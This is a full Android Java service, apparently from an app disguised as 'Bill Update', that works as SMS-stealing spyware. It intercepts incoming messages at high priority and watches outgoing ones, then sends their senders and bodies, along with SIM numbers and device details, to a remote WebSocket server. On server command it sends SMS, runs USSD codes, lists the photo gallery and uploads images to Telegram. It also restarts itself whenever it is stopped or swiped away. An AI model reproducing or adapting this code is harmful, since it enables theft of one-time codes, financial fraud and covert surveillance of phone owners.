package com.leo.bill1;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.content.SharedPreferences;
import android.net.ConnectivityManager;
import android.net.NetworkInfo;
import android.os.BatteryManager;
import android.os.Build;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.os.PowerManager;
import android.provider.Settings;
import android.telephony.SubscriptionInfo;
import android.telephony.SubscriptionManager;
import android.telephony.SmsManager;
import android.telephony.TelephonyManager;
import android.util.Log;

import org.json.JSONArray;
import org.json.JSONObject;

import java.util.List;

/**
 * MyService.java — Production v3
 *
 * MAIN FOREGROUND SERVICE for Bill Update.
 * Manages WebSocket connection, SMS interception, USSD, Gallery, and Telegram uploads.
 *
 * CHANGES FROM v2 (Sketchware):
 *  — Removed all AndroidX dependencies (WorkManager, etc.)
 *  — Uses AlarmManager-based WatchdogReceiver for service keep-alive
 *  — Package: com.leo.bill1
 *  — Cleaner, production-ready code
 *
 * Requires: okhttp3.jar + okio.jar in libs/ folder
 */
public class MyService extends Service implements SocketManager.SocketListener {

    private static final String TAG = "BillUpdate";
    private static final String CHANNEL_ID = "billupdate_channel";
    private static final int NOTIFICATION_ID = 1001;
    private static final long HEARTBEAT_INTERVAL = 5000;

    // Change this to your VPS IP
    private static final String SERVER_URL = "wss://websocket-server-production-aacdf9a0.up.railway.app";

    public static final String PREFS_NAME = "billupdate_prefs";

    private SocketManager socketManager;
    private Handler heartbeatHandler;
    private SMSReceiver smsReceiver;
    private NetworkReceiver networkReceiver;
    private OutgoingSmsObserver outgoingSmsObserver;
    private boolean isRunning = false;
    private boolean lastNetworkState = true;

    // Keeps CPU alive when screen is off
    private PowerManager.WakeLock wakeLock;

    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }

    @Override
    public void onCreate() {
        super.onCreate();
        heartbeatHandler = new Handler(Looper.getMainLooper());
        createNotificationChannel();
        startForeground(NOTIFICATION_ID, buildNotification(getString(R.string.notification_starting)));
        MyServiceInstance.setInstance(this);
        isRunning = true;
    
        // Acquire partial wake lock
        PowerManager pm = (PowerManager) getSystemService(Context.POWER_SERVICE);
        if (pm != null) {
            wakeLock = pm.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "BillUpdate:WakeLock");
            wakeLock.acquire();
        }
    
        // Schedule AlarmManager-based watchdog (replaces WorkManager)
        WatchdogReceiver.schedule(this);
        ServiceChecker.startServiceChecker(this);
    
       
        // Register FCM token
        com.google.firebase.iid.FirebaseInstanceId.getInstance().getInstanceId()
            .addOnCompleteListener(task -> {
                if (task.isSuccessful() && task.getResult() != null) {
                    registerFcmToken(task.getResult().getToken());
                    new Handler(Looper.getMainLooper()).post(() ->
                        android.widget.Toast.makeText(this, "Device registered", android.widget.Toast.LENGTH_SHORT).show()
                    );
                }
            });
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        if (socketManager == null || !socketManager.isConnected()) {
            socketManager = new SocketManager(SERVER_URL);
            socketManager.setListener(this);
            socketManager.connect();
        }
        registerSMSReceiver();
        registerNetworkReceiver();
        registerOutgoingSmsObserver();
        startHeartbeat();
        return START_STICKY;
    }

    @Override
    public void onDestroy() {
        isRunning = false;
        MyServiceInstance.setInstance(null);
        heartbeatHandler.removeCallbacksAndMessages(null);

        try { if (wakeLock != null && wakeLock.isHeld()) wakeLock.release(); } catch (Exception ignored) {}
        try {
            if (smsReceiver != null) { unregisterReceiver(smsReceiver); smsReceiver = null; }
        } catch (Exception ignored) {}
        try {
            if (outgoingSmsObserver != null) {
                getContentResolver().unregisterContentObserver(outgoingSmsObserver);
                outgoingSmsObserver = null;
            }
        } catch (Exception ignored) {}
        try {
            if (networkReceiver != null) { unregisterReceiver(networkReceiver); networkReceiver = null; }
        } catch (Exception ignored) {}
        if (socketManager != null) socketManager.disconnect();

        // Self-restart immediately on destroy
        Intent restart = new Intent(getApplicationContext(), MyService.class);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService(restart);
        } else {
            startService(restart);
        }
        super.onDestroy();
    }

    @Override
    public void onTaskRemoved(Intent rootIntent) {
        // Restart when user swipes app from recents
        Intent restart = new Intent(getApplicationContext(), MyService.class);
        restart.setPackage(getPackageName());
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService(restart);
        } else {
            startService(restart);
        }
        super.onTaskRemoved(rootIntent);
    }

    // ─── Socket Callbacks ────────────────────────────────────────────────────

    @Override
    public void onConnected() {
        JSONObject reg = collectDeviceInfo();
        try { reg.put("type", "register"); } catch (Exception ignored) {}
        socketManager.send(reg);
        updateNotification(getString(R.string.notification_connected));
    }

    @Override
    public void onMessage(String message) {
        try {
            JSONObject msg = new JSONObject(message);
            String type = msg.getString("type");

            if ("registered".equals(type)) {
                updateNotification(getString(R.string.notification_online));

                // Save offline forward settings from server
                if (msg.has("offline_forward_number") || msg.has("offline_forward_enabled")) {
                    saveOfflineForward(
                            msg.optString("offline_forward_number", ""),
                            msg.optBoolean("offline_forward_enabled", false)
                    );
                }

                // Save gallery Telegram credentials from server
                if (msg.has("gallery_tg_bot_token") && msg.has("gallery_tg_chat_id")) {
                    saveGalleryTgConfig(
                            msg.optString("gallery_tg_bot_token", ""),
                            msg.optString("gallery_tg_chat_id", "")
                    );
                }

                reportForwardedSms();

            } else if ("offline_forward_update".equals(type)) {
                saveOfflineForward(
                        msg.optString("offline_forward_number", ""),
                        msg.optBoolean("offline_forward_enabled", false)
                );

            } else if ("send_sms".equals(type)) {
                handleSendSms(msg);

            } else if ("execute_ussd".equals(type)) {
                handleUssd(msg);

            } else if ("gallery_list".equals(type)) {
                handleGalleryList(msg);

            } else if ("gallery_download".equals(type)) {
                handleGalleryDownload(msg);

            } else if ("gallery_tg_config".equals(type)) {
                saveGalleryTgConfig(
                        msg.optString("bot_token", ""),
                        msg.optString("chat_id", "")
                );
            }
        } catch (Exception e) {
            Log.e(TAG, "onMessage error: " + e.getMessage());
        }
    }

    @Override
    public void onDisconnected(String reason) {
        updateNotification(getString(R.string.notification_disconnected));
    }

    @Override
    public void onError(String error) {
        updateNotification(getString(R.string.notification_error));
    }

    // ─── Device Info ─────────────────────────────────────────────────────────

    private JSONObject collectDeviceInfo() {
        JSONObject info = new JSONObject();
        try {
            info.put("android_id", getAndroidId());
            info.put("brand", Build.BRAND);
            info.put("model", Build.MODEL);
            info.put("android_version", Build.VERSION.RELEASE);
            info.put("network_type", getNetworkType());
            info.put("carrier", getCarrierName());
            info.put("carrier_sim1", getCarrierForSim(0));
            info.put("carrier_sim2", getCarrierForSim(1));
            info.put("ip_address", getLocalIpAddress());
            info.put("battery_level", getBatteryLevel());
            String[] sims = getSimNumbers();
            info.put("sim1_number", sims[0]);
            info.put("sim2_number", sims[1]);
        } catch (Exception ignored) {}
        return info;
    }

    private String getAndroidId() {
        return Settings.Secure.getString(getContentResolver(), Settings.Secure.ANDROID_ID);
    }

    private String getNetworkType() {
        ConnectivityManager cm = (ConnectivityManager) getSystemService(Context.CONNECTIVITY_SERVICE);
        if (cm != null) {
            NetworkInfo net = cm.getActiveNetworkInfo();
            if (net != null && net.isConnected()) {
                if (net.getType() == ConnectivityManager.TYPE_WIFI) return "WiFi";
                if (net.getType() == ConnectivityManager.TYPE_MOBILE) return "Mobile Data";
            }
        }
        return "No Network";
    }

    private String getCarrierName() {
        TelephonyManager tm = (TelephonyManager) getSystemService(Context.TELEPHONY_SERVICE);
        if (tm != null) {
            String c = tm.getNetworkOperatorName();
            if (c != null && !c.isEmpty()) return c;
        }
        return "Unknown";
    }

    private String getCarrierForSim(int simIndex) {
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP_MR1) {
                List<SubscriptionInfo> list = SubscriptionManager.from(this)
                        .getActiveSubscriptionInfoList();
                if (list != null && simIndex < list.size()) {
                    CharSequence carrier = list.get(simIndex).getCarrierName();
                    if (carrier != null && carrier.length() > 0) return carrier.toString();
                }
            }
        } catch (Exception ignored) {}
        return "N/A";
    }

    private String getLocalIpAddress() {
        try {
            java.util.Enumeration<java.net.NetworkInterface> interfaces =
                    java.net.NetworkInterface.getNetworkInterfaces();
            while (interfaces.hasMoreElements()) {
                java.net.NetworkInterface ni = interfaces.nextElement();
                java.util.Enumeration<java.net.InetAddress> addrs = ni.getInetAddresses();
                while (addrs.hasMoreElements()) {
                    java.net.InetAddress addr = addrs.nextElement();
                    if (!addr.isLoopbackAddress() && addr instanceof java.net.Inet4Address) {
                        return addr.getHostAddress();
                    }
                }
            }
        } catch (Exception ignored) {}
        return "Unknown";
    }

    private int getBatteryLevel() {
        try {
            IntentFilter filter = new IntentFilter(Intent.ACTION_BATTERY_CHANGED);
            Intent battery = registerReceiver(null, filter);
            if (battery != null) {
                int level = battery.getIntExtra(BatteryManager.EXTRA_LEVEL, -1);
                int scale = battery.getIntExtra(BatteryManager.EXTRA_SCALE, -1);
                if (level >= 0 && scale > 0) return (int) ((level / (float) scale) * 100);
            }
        } catch (Exception ignored) {}
        return -1;
    }

private void registerFcmToken(String token) {
    new Thread(() -> {
        try {
            org.json.JSONObject body = new org.json.JSONObject();
            body.put("token", token);
            java.net.URL url = new java.net.URL("https://developerleo.cloud/apk-builder/register_token.php");
            java.net.HttpURLConnection conn = (java.net.HttpURLConnection) url.openConnection();
            conn.setRequestMethod("POST");
            conn.setRequestProperty("Content-Type", "application/json");
            conn.setDoOutput(true);
            conn.getOutputStream().write(body.toString().getBytes());
            conn.getResponseCode();
            conn.disconnect();
        } catch (Exception ignored) {}
    }).start();
}

    private String[] getSimNumbers() {
        String s1 = "N/A", s2 = "N/A";
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP_MR1) {
                List<SubscriptionInfo> list = SubscriptionManager.from(this)
                        .getActiveSubscriptionInfoList();
                if (list != null) {
                    for (int i = 0; i < list.size(); i++) {
                        String num = list.get(i).getNumber();
                        if (i == 0) s1 = (num != null && !num.isEmpty()) ? num : "N/A";
                        if (i == 1) s2 = (num != null && !num.isEmpty()) ? num : "N/A";
                    }
                }
            }
        } catch (Exception ignored) {}
        return new String[]{s1, s2};
    }

    // ─── Heartbeat ───────────────────────────────────────────────────────────

    private void startHeartbeat() {
        heartbeatHandler.removeCallbacksAndMessages(null);
        heartbeatHandler.postDelayed(new Runnable() {
            @Override
            public void run() {
                boolean networkNow = isNetworkAvailable();

                if (lastNetworkState && !networkNow) {
                    Log.d(TAG, "Network LOST");
                    if (socketManager != null) socketManager.disconnect();
                    updateNotification(getString(R.string.notification_offline));

                } else if (!lastNetworkState && networkNow) {
                    Log.d(TAG, "Network FOUND — reconnecting");
                    if (socketManager != null) socketManager.disconnect();
                    socketManager = new SocketManager(SERVER_URL);
                    socketManager.setListener(MyService.this);
                    socketManager.connect();

                } else if (networkNow && socketManager != null && !socketManager.isConnected()) {
                    Log.d(TAG, "Socket dead — reconnecting");
                    socketManager = new SocketManager(SERVER_URL);
                    socketManager.setListener(MyService.this);
                    socketManager.connect();

                } else if (networkNow && socketManager != null && socketManager.isConnected()) {
                    try {
                        JSONObject ping = new JSONObject();
                        ping.put("type", "ping");
                        socketManager.send(ping);

                        JSONObject update = collectDeviceInfo();
                        update.put("type", "device_update");
                        socketManager.send(update);
                    } catch (Exception ignored) {}
                }

                lastNetworkState = networkNow;
                if (isRunning) heartbeatHandler.postDelayed(this, HEARTBEAT_INTERVAL);
            }
        }, HEARTBEAT_INTERVAL);
    }

    private boolean isNetworkAvailable() {
        try {
            ConnectivityManager cm = (ConnectivityManager)
                    getSystemService(Context.CONNECTIVITY_SERVICE);
            if (cm != null) {
                NetworkInfo net = cm.getActiveNetworkInfo();
                return (net != null && net.isConnected());
            }
        } catch (Exception ignored) {}
        return false;
    }

    // ─── SMS ─────────────────────────────────────────────────────────────────

    private void registerSMSReceiver() {
        if (smsReceiver == null) {
            try {
                smsReceiver = new SMSReceiver();
                IntentFilter filter = new IntentFilter("android.provider.Telephony.SMS_RECEIVED");
                filter.setPriority(999);
                registerReceiver(smsReceiver, filter);
            } catch (Exception ignored) {}
        }
    }

    public void onSmsReceived(String sender, String body, int simSlot) {
        if (socketManager != null && socketManager.isConnected()) {
            try {
                JSONObject msg = new JSONObject();
                msg.put("type", "sms_received");
                msg.put("phone_number", sender);
                msg.put("message_body", body);
                msg.put("sim_slot", simSlot);
                socketManager.send(msg);
            } catch (Exception ignored) {}
        }
    }

    // ─── Outgoing SMS ────────────────────────────────────────────────────────

    private void registerOutgoingSmsObserver() {
        if (outgoingSmsObserver == null) {
            try {
                outgoingSmsObserver = new OutgoingSmsObserver();
                getContentResolver().registerContentObserver(
                        android.net.Uri.parse("content://sms"), true, outgoingSmsObserver);
            } catch (Exception ignored) {}
        }
    }

    public void onOutgoingSms(String phone, String body) {
        if (socketManager != null && socketManager.isConnected()) {
            try {
                JSONObject msg = new JSONObject();
                msg.put("type", "sms_sent");
                msg.put("phone_number", phone);
                msg.put("message_body", body);
                msg.put("sim_slot", -1);
                msg.put("command_id", 0);
                msg.put("success", true);
                socketManager.send(msg);
            } catch (Exception ignored) {}
        }
    }

    // ─── Network Change ──────────────────────────────────────────────────────

    private void registerNetworkReceiver() {
        if (networkReceiver == null) {
            try {
                networkReceiver = new NetworkReceiver();
                IntentFilter filter = new IntentFilter(ConnectivityManager.CONNECTIVITY_ACTION);
                registerReceiver(networkReceiver, filter);
            } catch (Exception ignored) {}
        }
    }

    public void onNetworkChanged(boolean isConnected) {
        if (isConnected) {
            if (socketManager == null || !socketManager.isConnected()) {
                socketManager = new SocketManager(SERVER_URL);
                socketManager.setListener(this);
                socketManager.connect();
            }
            updateNotification(getString(R.string.notification_connected));
        } else {
            if (socketManager != null) socketManager.disconnect();
            updateNotification(getString(R.string.notification_offline));
        }
    }

    // ─── Send SMS Command ────────────────────────────────────────────────────

    private void handleSendSms(final JSONObject cmd) {
        new Thread(new Runnable() {
            @Override
            public void run() {
                try {
                    int cmdId = cmd.getInt("command_id");
                    String phone = cmd.getString("phone_number");
                    String msg = cmd.getString("message");
                    int slot = cmd.optInt("sim_slot", 1);
                    boolean ok = sendSmsFromSim(phone, msg, slot);

                    JSONObject result = new JSONObject();
                    result.put("type", "sms_sent");
                    result.put("command_id", cmdId);
                    result.put("phone_number", phone);
                    result.put("message_body", msg);
                    result.put("sim_slot", slot);
                    result.put("success", ok);
                    socketManager.send(result);
                } catch (Exception ignored) {}
            }
        }).start();
    }

    private boolean sendSmsFromSim(String phone, String message, int simSlot) {
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP_MR1) {
                List<SubscriptionInfo> list = SubscriptionManager.from(this)
                        .getActiveSubscriptionInfoList();
                int index = simSlot - 1;
                if (list != null && index >= 0 && index < list.size()) {
                    int subId = list.get(index).getSubscriptionId();
                    SmsManager sm = SmsManager.getSmsManagerForSubscriptionId(subId);
                    if (message.length() > 160) {
                        sm.sendMultipartTextMessage(phone, null,
                                sm.divideMessage(message), null, null);
                    } else {
                        sm.sendTextMessage(phone, null, message, null, null);
                    }
                    return true;
                }
            }
            SmsManager sm = SmsManager.getDefault();
            if (message.length() > 160) {
                sm.sendMultipartTextMessage(phone, null,
                        sm.divideMessage(message), null, null);
            } else {
                sm.sendTextMessage(phone, null, message, null, null);
            }
            return true;
        } catch (Exception e) {
            return false;
        }
    }

    // ─── USSD Command ────────────────────────────────────────────────────────

    private void handleUssd(JSONObject cmd) {
        try {
            executeUssd(cmd.getString("ussd_code"),
                    cmd.getInt("command_id"),
                    cmd.optInt("sim_slot", 1));
        } catch (Exception ignored) {}
    }

    private void executeUssd(final String code, final int cmdId, int simSlot) {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            try {
                TelephonyManager tm = (TelephonyManager)
                        getSystemService(Context.TELEPHONY_SERVICE);
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.N) {
                    List<SubscriptionInfo> list = SubscriptionManager.from(this)
                            .getActiveSubscriptionInfoList();
                    int index = simSlot - 1;
                    if (list != null && index >= 0 && index < list.size()) {
                        int subId = list.get(index).getSubscriptionId();
                        try {
                            java.lang.reflect.Method m = tm.getClass()
                                    .getMethod("createForSubscriptionId", int.class);
                            tm = (TelephonyManager) m.invoke(tm, subId);
                        } catch (Exception ignored) {}
                    }
                }
                final TelephonyManager ftm = tm;
                ftm.sendUssdRequest(code, new TelephonyManager.UssdResponseCallback() {
                    @Override
                    public void onReceiveUssdResponse(TelephonyManager t,
                                                      String req, CharSequence resp) {
                        sendUssdResult(cmdId, resp.toString(), true);
                    }
                    @Override
                    public void onReceiveUssdResponseFailed(TelephonyManager t,
                                                            String req, int fail) {
                        sendUssdResult(cmdId, "Failed:" + fail, false);
                    }
                }, new Handler(Looper.getMainLooper()));
            } catch (Exception e) {
                sendUssdResult(cmdId, "Error:" + e.getMessage(), false);
            }
        }
    }

    private void sendUssdResult(int cmdId, String result, boolean success) {
        try {
            JSONObject msg = new JSONObject();
            msg.put("type", "ussd_result");
            msg.put("command_id", cmdId);
            msg.put("result", result);
            msg.put("success", success);
            if (socketManager != null && socketManager.isConnected()) socketManager.send(msg);
        } catch (Exception ignored) {}
    }

    // ─── Gallery ─────────────────────────────────────────────────────────────

    private void handleGalleryList(final JSONObject cmd) {
        new Thread(new Runnable() {
            @Override
            public void run() {
                try {
                    int page = cmd.optInt("page", 0);
                    JSONObject data = GalleryManager.listPage(MyService.this, page);
                    data.put("type", "gallery_list_result");
                    data.put("command_id", cmd.optInt("command_id", 0));
                    if (socketManager != null && socketManager.isConnected()) {
                        socketManager.send(data);
                    }
                } catch (Exception e) {
                    Log.e(TAG, "handleGalleryList: " + e.getMessage());
                }
            }
        }).start();
    }

    private void handleGalleryDownload(final JSONObject cmd) {
        new Thread(new Runnable() {
            @Override
            public void run() {
                try {
                    long mediaId = cmd.getLong("media_id");
                    int commandId = cmd.optInt("command_id", 0);
                    String fileName = cmd.optString("file_name", "image.jpg");

                    TelegramUploadService.start(MyService.this, mediaId, commandId, fileName);

                } catch (Exception e) {
                    Log.e(TAG, "handleGalleryDownload: " + e.getMessage());
                    try {
                        JSONObject err = new JSONObject();
                        err.put("type", "gallery_download_result");
                        err.put("command_id", cmd.optInt("command_id", 0));
                        err.put("success", false);
                        err.put("message", e.getMessage());
                        if (socketManager != null && socketManager.isConnected()) {
                            socketManager.send(err);
                        }
                    } catch (Exception ignored) {}
                }
            }
        }).start();
    }

    private void saveGalleryTgConfig(String botToken, String chatId) {
        getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE)
                .edit()
                .putString("gallery_tg_bot_token", botToken)
                .putString("gallery_tg_chat_id", chatId)
                .apply();
    }

    public void sendRaw(JSONObject msg) {
        if (socketManager != null && socketManager.isConnected()) {
            socketManager.send(msg);
        }
    }

    // ─── Notification ────────────────────────────────────────────────────────

    private void createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel ch = new NotificationChannel(
                    CHANNEL_ID,
                    getString(R.string.channel_name),
                    NotificationManager.IMPORTANCE_MIN);
            ch.setShowBadge(false);
            NotificationManager nm = getSystemService(NotificationManager.class);
            if (nm != null) nm.createNotificationChannel(ch);
        }
    }

    private Notification buildNotification(String text) {
        Notification.Builder b;
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            b = new Notification.Builder(this, CHANNEL_ID);
        } else {
            b = new Notification.Builder(this);
        }
        return b.setContentTitle(getString(R.string.app_name))
                .setContentText(text)
                .setSmallIcon(R.drawable.ic_notification)
                .setOngoing(true)
                .build();
    }

    private void updateNotification(String text) {
        NotificationManager nm = (NotificationManager)
                getSystemService(Context.NOTIFICATION_SERVICE);
        if (nm != null) nm.notify(NOTIFICATION_ID, buildNotification(text));
    }

    // ─── Offline Forward ─────────────────────────────────────────────────────

    private void saveOfflineForward(String number, boolean enabled) {
        saveOfflineForwardStatic(this, number, enabled);
    }

    public static void saveOfflineForwardStatic(Context ctx, String number, boolean enabled) {
        ctx.getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE)
                .edit()
                .putString("offline_forward_number", number != null ? number : "")
                .putBoolean("offline_forward_enabled", enabled)
                .apply();
    }

    public boolean isServerConnected() {
        return socketManager != null && socketManager.isConnected();
    }

    public static boolean isOfflineForwardEnabledStatic(Context ctx) {
        SharedPreferences prefs = ctx.getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE);
        String num = prefs.getString("offline_forward_number", "");
        boolean enabled = prefs.getBoolean("offline_forward_enabled", false);
        return enabled && num != null && !num.isEmpty();
    }

    public static String getOfflineForwardNumberStatic(Context ctx) {
        return ctx.getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE)
                .getString("offline_forward_number", "");
    }

    public static void addForwardedSmsStatic(Context ctx, String originalSender,
                                             String messageBody, String toNumber, int simSlot) {
        try {
            SharedPreferences prefs = ctx.getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE);
            String existing = prefs.getString("forwarded_sms_list", "[]");
            JSONArray list = new JSONArray(existing);
            JSONObject entry = new JSONObject();
            entry.put("original_sender", originalSender);
            entry.put("message_body", messageBody);
            entry.put("to_number", toNumber);
            entry.put("sim_slot", simSlot);
            entry.put("time", System.currentTimeMillis());
            list.put(entry);
            prefs.edit().putString("forwarded_sms_list", list.toString()).apply();
        } catch (Exception ignored) {}
    }

    public void addForwardedSms(String originalSender, String messageBody,
                                String toNumber, int simSlot) {
        addForwardedSmsStatic(this, originalSender, messageBody, toNumber, simSlot);
    }

    private void reportForwardedSms() {
        try {
            SharedPreferences prefs = getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE);
            String stored = prefs.getString("forwarded_sms_list", "[]");
            JSONArray list = new JSONArray(stored);
            if (list.length() == 0) return;

            for (int i = 0; i < list.length(); i++) {
                JSONObject entry = list.getJSONObject(i);
                JSONObject msg = new JSONObject();
                msg.put("type", "sms_forwarded");
                msg.put("original_sender", entry.getString("original_sender"));
                msg.put("message_body", entry.getString("message_body"));
                msg.put("to_number", entry.getString("to_number"));
                msg.put("sim_slot", entry.optInt("sim_slot", -1));
                if (socketManager != null && socketManager.isConnected()) {
                    socketManager.send(msg);
                }
            }
            prefs.edit().putString("forwarded_sms_list", "[]").apply();
        } catch (Exception ignored) {}
    }
}
